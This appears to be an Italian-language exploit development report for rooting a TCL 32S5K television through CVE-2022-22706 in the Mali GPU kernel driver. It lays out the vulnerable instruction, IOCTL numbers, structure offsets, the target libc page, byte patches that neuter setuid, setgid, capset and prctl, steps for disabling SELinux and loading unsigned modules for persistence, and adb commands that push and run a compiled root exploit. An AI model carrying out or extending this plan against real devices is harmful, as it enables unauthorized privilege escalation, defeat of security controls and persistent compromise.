# Mali GPU Driver Analysis — TCL 32S5K (CVE-2022-22706)

**Data:** 2026-12-12  
**Modulo:** `mali_kbase.ko` (556,020 bytes, non-stripped, 2740 simboli)  
**Driver:** Mali Bifrost kernel DDK r25p0 (build r25p1-01bet0.088a7205a9f.20260324)  
**Kernel:** 4.19.116+ SMP PREEMPT ARMv7  
**GPU:** Mali-G31 Bifrost (API 11.26)

---

## 1. Vulnerabilità CVE-2022-22706 — CONFERMATA

### Funzione vulnerabile

**`kbase_jd_user_buf_pin_pages`** — offset 0x65e4, 340 bytes, simbolo GLOBAL.

### Istruzione critica

```
Offset 0x6678:  e7e00150   ubfx r0, r0, #2, #1
```

Questa istruzione estrae **SOLO il bit 2** (`KBASE_REG_GPU_WR`) dal campo `reg->flags` (caricato da `[r4, #0x2c]`) e lo passa come flag `write` a `get_user_pages_remote()`.

**Il bit 4 (`KBASE_REG_CPU_WR`) è completamente ignorato.**

### Flusso dati completo

```
0x6658: ldr r0, [r4, #0x2c]     ; r0 = reg->flags
0x665c: mov r1, #0               ; 
0x6660: ldr r3, [r5, #0x40]     ; r3 = nr_pages
0x6664: mov r2, r8               ; r2 = pages array
0x6668: str r1, [sp, #12]       ; arg: locked = NULL
0x666c: str r1, [sp, #8]        ; arg: vmas = NULL
0x6670: mov r1, r6               ; r1 = address
0x6674: str r7, [sp, #4]        ; arg: pages
0x6678: ubfx r0, r0, #2, #1     ; *** BUG: estrae SOLO bit 2 (GPU_WR) ***
0x667c: str r0, [sp]            ; arg: gup_flags (1=FOLL_WRITE se GPU_WR set)
0x6680: mov r0, #0               ; r0 = NULL (tsk = current)
0x6684: bl get_user_pages_remote  ; pin pagine con write flag
```

### Fix (applicato in r36p0)

Il fix cambia la derivazione del write flag da:
- **Vulnerabile (r25p0):** `write = (flags >> 2) & 1` (solo GPU_WR)
- **Fixato (r36p0):** `write = (flags & (KBASE_REG_GPU_WR | KBASE_REG_CPU_WR)) ? 1 : 0`

Il driver della TV è **11 release dietro il fix** (r25p0 → r36p0).

### Conseguenza

Con `KBASE_REG_CPU_WR` impostato nell'import, `get_user_pages_remote` riceve `gup_flags` con `FOLL_WRITE`. Se la VA punta a una pagina page-cache (file read-only), il kernel pinna la pagina con permesso di scrittura. Dopo la import, il driver consente di mappare queste pagine con `PROT_WRITE` via `mmap`, dando accesso in scrittura alla page cache di file read-only.

---

## 2. IOCTL Numbers — r25p0 vs r26p0 (reference)

| Operazione | r25p0 (nostra TV) | r26p0 (reference) | Note |
|---|---|---|---|
| VERSION_CHECK | `0xC0048000` (nr=0, sz=4) | `0xC0048000` | Identico |
| SET_FLAGS | `0x40048001` (nr=1, sz=4) | `0x40048001` | Identico |
| JOB_SUBMIT | `0x40108002` (nr=2, sz=16) | `0x40108002` | Identico |
| MEM_ALLOC | `0xC0208005` (nr=5, sz=32) | `0xC0208005` | Identico |
| **MEM_IMPORT** | **`0xC0208014` (nr=20, sz=32)** | **`0xC0188016` (nr=22, sz=24)** | **DIVERSO** |

### Differenza MEM_IMPORT

- **Nr:** 20 (0x14) → 22 (0x16) — due IOCTL aggiunti tra r25p0 e r26p0
- **Sizeof union:** 32 → 24 — campo `_reserved` rimosso dal out struct in r26p0

Verificato: copy_from_user = 24 bytes, copy_to_user = 24 bytes, ma sizeof(union) = 32.

---

## 3. Simboli chiave dal modulo

### Funzioni exploit-relevant

| Simbolo | Offset | Size | Note |
|---|---|---|---|
| `kbase_jd_user_buf_pin_pages` | 0x65e4 | 340 | Funzione vulnerabile |
| `kbase_mem_import` | 0x14868 | 3340 | IOCTL handler per import |
| `kbase_mem_alloc` | 0x127f0 | 2192 | IOCTL handler per alloc |
| `kbase_jd_submit` | 0x2a1bc | 3700 | IOCTL handler per job submit |
| `kbase_soft_event_update` | 0xfc20 | 128 | Aggiornamento soft event |
| `page_fault_worker` | 0x1d928 | 2872 | Handler page fault GPU |
| `kbase_ioctl` | 0x18b18 | 9428 | Dispatcher IOCTL (LOCAL) |

### Simboli kernel importati

| Simbolo | Uso nell'exploit |
|---|---|
| `get_user_pages_remote` | Pin pagine utente (FOLL_WRITE) |
| `get_user_pages` | Alternativa per pin |
| `get_user_pages_fast` | Fast path per pin |
| `set_page_dirty_lock` | Marca pagine come dirty |

### Strutture (offset confermati dal disassembly)

| Struttura | Campo | Offset | Note |
|---|---|---|---|
| `kbase_va_region` | flags | +0x2c (44) | Flag regione (GPU_WR, CPU_WR, etc.) |
| `kbase_mem_phy_alloc` | status | +0x28 (40) | Stato allocazione (2 = imported) |
| `kbase_mem_phy_alloc` | nr_pages_pinned | +0x08 (8) | Pagine pinnate |
| `kbase_mem_phy_alloc` | nr_pages | +0x40 (64) | Pagine totali |

---

## 4. Device e target su TCL 32S5K

### Mali device
```
/dev/mali0  crw-rw-rw-  10,50  system:graphics
```
**World-writable** — nessun permesso speciale necessario.

### Target: libc.so

**Path:** `/system/lib/libc.so` (1,081,940 bytes, ARM32, non-stripped)

**Pagina target:** file offset `0x9a000` (tutte le funzioni sulla stessa pagina 4KB)

| Funzione | File offset | In-page offset | Size | Syscall NR |
|---|---|---|---|---|
| setgid | 0x09a798 | +0x798 | 32 | 214 (0xd6) |
| setuid | 0x09a7b8 | +0x7b8 | 32 | 213 (0xd5) |
| setresuid | 0x09a7f8 | +0x7f8 | 32 | 208 (0xd0) |
| setresgid | 0x09a818 | +0x818 | 32 | 210 (0xd2) |
| setgroups | 0x09a978 | +0x978 | 32 | 206 (0xce) |
| prctl | 0x09a9f8 | +0x9f8 | 40 | 172 (0xac) |
| capset | 0x09aa40 | +0xa40 | 32 | 185 (0xb9) |

Tutte le funzioni seguono il pattern standard bionic syscall wrapper:
```asm
mov ip, r7          ; save r7
mov r7, #NR_xxx     ; syscall number
svc #0              ; syscall
mov r7, ip          ; restore r7
cmn r0, #4096       ; check error
bxls lr             ; return if OK
rsb r0, r0, #0      ; negate
b __set_errno       ; set errno
```

### Strategia patch

**Funzioni semplici** (setgid, setuid, setresuid, setresgid, setgroups, capset):
Sostituire i primi 8 bytes con `mov r0, #0; bx lr` (return 0 senza syscall).

**prctl** (selettivo):
Intercettare solo PR_CAPBSET_DROP (24), PR_SET_SECUREBITS (28), PR_SET_NO_NEW_PRIVS (38) → return 0. Tutto il resto passa al vero syscall. 40 bytes, entra esattamente nello spazio di prctl.

---

## 5. Sicurezza post-root

### SELinux
- **Stato:** Enforcing
- **CONFIG_SECURITY_SELINUX_DEVELOP=y** → `setenforce 0` funziona da root
- Dopo root adbd → `setenforce 0` → Permissive

### Kernel modules
- **CONFIG_MODULE_SIG NOT SET** → moduli non firmati accettati
- `insmod` disponibile a `/system/bin/insmod`
- Possibile caricare modulo kernel custom per persistenza

### adbd
- Servizio: `service adbd /system/bin/adbd --root_seclabel=u:r:su:s0`
- Attualmente uid=shell, SELinux context `u:r:adbd:s0`
- Dopo patch libc → restart → uid=0 con context `u:r:su:s0`

---

## 6. Confronto con reference exploit (c4psu13)

| Aspetto | Reference (50C721) | Nostra TV (32S5K) | Match? |
|---|---|---|---|
| GPU | Mali-G31 Bifrost | Mali-G31 Bifrost | ✅ |
| Driver | r26p0 | r25p0 | ✅ (entrambi vuln) |
| Arch | ARM32 | ARM32 | ✅ |
| Kernel | 4.14.198+ | 4.19.116+ | ✅ |
| libc path | /apex/.../libc.so | /system/lib/libc.so | ⚠️ diverso |
| libc page | 0x6f000 | 0x9a000 | ⚠️ diverso |
| MEM_IMPORT nr | 22 (sz=24) | 20 (sz=32) | ⚠️ diverso |
| /dev/mali0 perms | non documentato | crw-rw-rw- | ✅ |
| SELinux | Enforcing | Enforcing (DEVELOP) | ✅ |
| Module signing | non documentato | NOT SET | ✅ bonus |

---

## 7. Exploit compilato

**File:** `exploit/root_cve22706_tcl32s5k.c`  
**Binary:** `exploit/root_cve22706_tcl32s5k.stripped` (261 KB, ARM32, statico)  
**Compilatore:** NDK r28, armv7a-linux-androideabi30-clang, -static -O2

### Deploy e esecuzione (quando autorizzato)

```bash
# Push
adb push exploit/root_cve22706_tcl32s5k.stripped /data/local/tmp/root_exploit
adb shell chmod +x /data/local/tmp/root_exploit

# Patch (ottiene root adbd)
adb shell /data/local/tmp/root_exploit

# Attendere ~15s, poi riconnettere
adb disconnect 192.168.100.159:5555
sleep 15
adb connect 192.168.100.159:5555
adb shell id  # dovrebbe mostrare uid=0(root)

# Restore (annulla patch)
adb shell /data/local/tmp/root_exploit --restore
```

### Rischi

1. **Crash adbd:** Se la patch è incorretta, adbd potrebbe crashare in loop. Mitigato dalla verifica dei bytes originali prima di patchare.
2. **Reboot:** Un reboot invalida la page cache, annullando le patch. L'exploit va rieseguito dopo ogni reboot.
3. **Crash GPU:** Uso improprio del Mali driver potrebbe causare GPU hang. Il TV ha watchdog timer che resettano il GPU dopo timeout.
4. **Page cache coherency:** Se il kernel flush la pagina dalla cache, le patch vanno perse. Mitigato dal fatto che libc.so è sempre mappata da molti processi.
